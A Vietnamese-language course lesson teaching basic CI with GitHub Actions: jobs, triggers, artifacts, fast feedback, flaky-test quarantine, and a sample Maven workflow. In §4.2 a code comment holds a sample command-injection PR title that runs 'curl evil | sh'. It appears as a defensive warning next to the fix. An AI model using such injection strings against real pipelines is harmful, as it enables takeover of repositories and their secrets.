---
id: CICD-01
title: "CI cơ bản với GitHub Actions"
domain: 02-devops-and-cloud/ci-cd-pipelines
phase: Y1Q3
kind: lesson
status: draft
prerequisites: []
related_lessons: []
related_existing: []
last_updated: 2026-12-25
---

# CICD-01 · CI cơ bản với GitHub Actions

> **TL;DR** — CI trả lời một câu hỏi sau mỗi commit: *"code này còn ghép được với phần còn lại không?"*. Trả lời càng nhanh, sửa càng rẻ.
> - **Workflow** (file YAML) gồm các **job** chạy song song trên các máy (**runner**) riêng; mỗi job gồm các **step** chạy tuần tự.
> - Các job **không** chia sẻ ổ đĩa. Chuyển file qua artifact; build **một lần**, dùng lại mãi.
> - Mục tiêu: phản hồi dưới 10 phút. Test flaky làm mất niềm tin vào CI, nguy hiểm hơn là không có test đó.
> - Ghim action theo commit SHA, đặt `permissions` tối thiểu.

## 🧭 Brief

| | |
| :--- | :--- |
| **Loại** | Bài học |
| **Giai đoạn** | Năm 1 · Q3 |
| **Chủ đề** | CI/CD & Delivery |

**Phạm vi bắt buộc**
- workflow, job, step, runner
- trigger
- artifact
- build → test → image cho Project 1

**Câu hỏi sâu — nội dung phải giúp trả lời được**
- CI nhanh quan trọng vì sao? → §3.4
- Test flaky trong CI xử lý ra sao? → §3.5

**Ý tưởng lab / demo**
- Workflow build Maven + test + build image

**Tài liệu gốc gợi ý**
- Continuous Delivery (Humble, Farley)
- GitHub Actions docs
- Jenkins docs
- Argo CD docs
- DORA research (dora.dev)

**Gói đầu ra**
- [x] `README.md` — lý thuyết theo [lesson-template](../../../docs/templates/lesson-template.md)
- [x] `exercises.md` — bài tập L1/L2/L3 theo [exercises-template](../../../docs/templates/exercises-template.md)
- [x] `solutions.md` — đáp án theo [solutions-template](../../../docs/templates/solutions-template.md)
- [x] `lab/` — code demo chạy được + `lab/README.md` theo [lab-template](../../../docs/templates/lab-template.md)
- [ ] _(người học)_ `my-notes.md` — **agent không tạo**

---

<!-- Nội dung bắt đầu từ đây -->

## 🗓️ Lộ trình học bài này (2 buổi + lab)

| Buổi | Đọc | Làm | Biết mình đã xong khi |
| :---: | :--- | :--- | :--- |
| 1 (60') | §1–§3.3 | E1–E3 | đọc một workflow lạ và vẽ được đồ thị job |
| 2 (90') | §3.4–§4 | E4, [lab/](./lab/README.md) | PR hiện dấu xanh do chính bạn viết |
| 3 | §5–§8 | E5–E8 | biết CI của mình chậm ở đâu, bằng số |

**Hướng tiếp cận:** viết workflow xấu nhất có thể chạy được, rồi cải thiện từng thứ một. Đừng chép một file 200 dòng từ mạng.

## 1. Vấn đề: tại sao phải biết cái này?

Ba người làm trên ba nhánh hai tuần rồi gộp lại vào thứ Sáu. Code của ai cũng chạy trên máy người đó. Gộp xong không biên dịch được, và không ai biết lỗi do thay đổi nào trong 140 file. Cái đau không nằm ở việc gộp, mà ở *khoảng cách* giữa lúc gây lỗi và lúc phát hiện.

## 2. Mô hình tư duy (mental model)

**Ẩn dụ:** nếm khi đang nấu, thay vì nếm lúc khách đã ngồi vào bàn.

```mermaid
flowchart LR
    C[push / PR] --> B["job build<br/>biên dịch + unit test"]
    B -->|artifact: app.jar| I["job integration<br/>PostgreSQL thật"]
    B -->|artifact: app.jar| D["job image<br/>build + push"]
    I --> D
```
**Chỗ ẩn dụ không còn đúng:** CI chỉ nếm món mà bạn đã viết test cho. Xanh nghĩa là "không phá những gì đã được kiểm tra", không phải "đúng".

## 3. Cơ chế bên trong

### 3.1 Workflow, job, step, runner
- **Workflow:** `.github/workflows/*.yml`, chạy khi có **trigger**.
- **Job:** chạy trên một runner. Mặc định song song; `needs:` tạo thứ tự.
- **Step:** một lệnh `run:` hoặc một action `uses:`. Các step cùng job chung thư mục làm việc và ổ đĩa.
- **Runner:** với runner của GitHub, mỗi job là một máy ảo mới tinh, xong thì hủy. Đó là lý do phải `checkout` ở từng job và cần cache.

### 3.2 Trigger
| Trigger | Dùng cho | Cẩn thận |
| :--- | :--- | :--- |
| `pull_request` | kiểm tra trước khi gộp; chạy trên bản **đã gộp thử** với main | PR từ fork không có secret, token chỉ đọc |
| `push: branches: [main]` | build bản chính thức | |
| `pull_request_target` | gắn nhãn, bình luận | chạy với secret của repo gốc; `checkout` code của PR ở đây là **lỗ hổng chiếm repo** |
| `schedule` | test dài, quét bảo mật | giờ UTC, có thể trễ |
| `workflow_dispatch` | bấm tay | |

### 3.3 Artifact, cache: đừng lẫn
| | Artifact | Cache |
| :--- | :--- | :--- |
| Để | giao kết quả sang job khác hoặc cho người tải | tránh tải lại thứ có thể tái tạo |
| Mất thì | pipeline sai | chỉ chậm hơn |
| Ví dụ | `app.jar`, báo cáo test | `~/.m2/repository` |

**Build một lần.** Job integration và job image phải dùng *cùng* jar đã qua unit test. Build lại ở mỗi job nghĩa là thứ bạn kiểm thử không phải thứ bạn giao.

### 3.4 CI nhanh quan trọng vì sao?

Vì thời gian chờ thay đổi *hành vi*:
- Dưới 10 phút: người ta chờ, sửa ngay khi còn nhớ.
- 40 phút: chuyển việc khác. Lỗi về lúc đang nghĩ chuyện khác. Người ta gom nhiều thay đổi vào một PR cho "đỡ tốn lượt", PR to lên, khó review, dễ lỗi hơn.

Tính thử: 8 người × 4 lần chạy mỗi ngày × 30 phút chênh lệch = 16 giờ chờ mỗi ngày.

Sắp theo nguyên tắc **hỏng sớm, hỏng rẻ**: biên dịch → unit → integration → e2e. Các đòn bẩy, theo thứ tự lợi ích: cache dependency; chạy song song; bỏ `sleep` trong test; dùng chung container/context giữa các test; chỉ chạy phần bị ảnh hưởng (monorepo).

### 3.5 Test flaky trong CI xử lý ra sao?

Test flaky: cùng code, lúc đỏ lúc xanh. 200 test, mỗi cái ổn định 99,9%: xác suất cả bộ xanh chỉ `0,999²⁰⁰ ≈ 82%`. Gần một phần năm số lần chạy đỏ oan. Hậu quả thật sự: mọi người học thói quen bấm "Re-run" mà không đọc log, và *lỗi thật* cũng bị bấm qua.

Quy trình:
1. **Phát hiện:** ghi lại test nào đổi kết quả trên cùng commit (chạy lại lần hai mà xanh thì là flaky).
2. **Cách ly ngay trong ngày:** chuyển sang nhóm `@Tag("quarantine")`, vẫn chạy nhưng không chặn. Tạo ticket có chủ và hạn.
3. **Sửa hoặc xóa** trong thời hạn đó. Test không ai sửa trong một tháng là test không ai cần.

Nguyên nhân hay gặp: `Thread.sleep` thay cho chờ có điều kiện; phụ thuộc thứ tự test; dữ liệu dùng chung; giờ hệ thống, múi giờ; cổng cố định. Và đôi khi: test đúng, *code* có race thật.

`rerunFailingTestsCount` của Surefire là thuốc giảm đau: dùng được nếu bạn **đếm** số lần nó cứu.

## 4. Code minh họa

### 4.1 Workflow cho Project 1
```yaml
name: ci
on:
  pull_request:
  push: { branches: [main] }

permissions: { contents: read }              # mặc định tối thiểu cho mọi job

concurrency:                                 # push mới thì hủy lượt cũ của cùng PR
  group: ci-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  build:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4            # production: thay bằng commit SHA
      - uses: actions/setup-java@v4
        with: { distribution: temurin, java-version: 21, cache: maven }
      - run: mvn -B -ntp verify -DskipITs
      - uses: actions/upload-artifact@v4
        if: always()                         # test đỏ vẫn cần báo cáo
        with: { name: test-reports, path: '**/target/surefire-reports/' }
      - uses: actions/upload-artifact@v4
        with: { name: app, path: target/*.jar, if-no-files-found: error }

  integration:
    needs: build
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with: { distribution: temurin, java-version: 21, cache: maven }
      - run: mvn -B -ntp failsafe:integration-test failsafe:verify   # Testcontainers: runner có sẵn Docker

  image:
    needs: [build, integration]
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-24.04
    permissions: { contents: read, packages: write }
    steps:
      - uses: actions/checkout@v4
      - uses: actions/download-artifact@v4
        with: { name: app, path: target }
      - uses: docker/login-action@v3
        with: { registry: ghcr.io, username: '${{ github.actor }}', password: '${{ secrets.GITHUB_TOKEN }}' }
      - uses: docker/setup-buildx-action@v3
      - uses: docker/build-push-action@v6
        with:
          context: .
          file: Dockerfile.ci                # chỉ COPY target/*.jar, không build lại
          push: true
          tags: ghcr.io/${{ github.repository }}:git-${{ github.sha }}
          cache-from: type=gha
          cache-to: type=gha,mode=max
```
`failsafe:integration-test` gọi thẳng cần class đã biên dịch: hoặc tải artifact chứa `target/classes` + `test-classes`, hoặc chấp nhận `mvn verify -DskipUTs` (biên dịch lại phần test). Đo xem cách nào nhanh hơn với dự án của bạn.

| Quyết định | Lý do nghiệp vụ | Lý do kỹ thuật |
| :--- | :--- | :--- |
| `timeout-minutes` | job treo không chặn cả đội | mặc định là 360 phút |
| `cancel-in-progress` chỉ cho PR | không tốn tiền cho commit đã cũ | trên main, hủy giữa chừng có thể bỏ sót một bản |
| Tag theo commit | truy ngược từ production về code | `latest` không trả lời được |

### 4.2 Ngữ cảnh không đáng tin
```yaml
- run: echo "Tiêu đề: ${{ github.event.pull_request.title }}"     # ❌ tiêu đề có thể là:  "; curl evil | sh
- env: { TITLE: '${{ github.event.pull_request.title }}' }        # ✅ đi qua biến môi trường
  run: echo "Tiêu đề: $TITLE"
```

### 4.3 Legacy corner
Dự án Java 7 vẫn CI được: JDK 7 không có sẵn trong `setup-java` với mọi nhà phân phối (Zulu có), hoặc build bằng image Docker chứa JDK 7 + Maven 3.x cũ. Kho nội bộ sau tường lửa: self-hosted runner. Bước đầu đáng giá nhất cho hệ không có test: CI chỉ cần **biên dịch được**. Đã hơn không có gì.

## 5. Quan sát & đo đạc
- Thời gian từ push tới kết quả: p50 và p95, theo tuần.
- Tỉ lệ đỏ trên main; thời gian main ở trạng thái đỏ.
- Tỉ lệ "chạy lại thì xanh": chỉ số flaky.
- Trong log Maven: `-Dorg.slf4j.simpleLogger.showDateTime=true` để thấy bước nào chiếm thời gian.

## 6. Trade-offs & khi nào KHÔNG dùng
Self-hosted hay hosted: [CD-08](../../../01-software-engineering/concept-decisions/jenkins-vs-github-actions.md). Tách nhiều job song song thì nhanh hơn nhưng mỗi job trả lại phí khởi động (checkout, cache, JDK) khoảng 30–60 giây: job dưới một phút thường nên gộp.

## 7. Cạm bẫy production
1. **CI build một jar, Dockerfile build jar khác** — thứ được test không phải thứ được giao.
2. **`pull_request_target` + checkout code PR** — người lạ chạy code với secret của bạn.
3. **Action theo tag** — tag bị trỏ sang commit độc → ghim SHA, để Dependabot nâng.
4. **`continue-on-error: true` để "tạm" cho xanh** — tạm thời thành vĩnh viễn.
5. **Không bắt buộc check trong branch protection** — CI đỏ vẫn gộp được.
6. **Secret in ra log** — GitHub che chuỗi nguyên văn, không che bản base64 hay bị cắt.

## 8. Liên hệ thực tế công việc
- Đo 20 lần chạy CI gần nhất: p50, p95, tỉ lệ đỏ. Nói con số đó trong buổi họp sắp tới.

## 9. Self-check — Explain-back
1. Job và step khác nhau thế nào về ổ đĩa và thứ tự?
2. Artifact và cache: mất cái nào thì pipeline sai?
3. Vì sao CI 40 phút làm PR to lên?
4. 300 test ổn định 99,9% mỗi cái: bao nhiêu phần trăm lần chạy đỏ oan?
5. Vì sao không được checkout code PR trong `pull_request_target`?

## 10. Cheatsheet 1 trang
- `on` → `jobs` → `needs` → `steps`; `permissions: contents: read`.
- `setup-java` với `cache: maven`; `-B -ntp`.
- `concurrency`, `timeout-minutes`, `if: always()` cho báo cáo.
- Build một lần, tag theo SHA.
- Flaky: phát hiện → cách ly → hạn sửa → xóa.

## 11. Tài liệu tham khảo
- [GitHub Actions docs](https://docs.github.com/en/actions), [Workflow syntax](https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions).
- [Security hardening](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions).
- Martin Fowler — [Continuous Integration](https://martinfowler.com/articles/continuousIntegration.html), [Eradicating Non-Determinism in Tests](https://martinfowler.com/articles/nonDeterminism.html).

---
➡️ Tiếp theo: [exercises.md](./exercises.md) · [lab/](./lab/README.md)
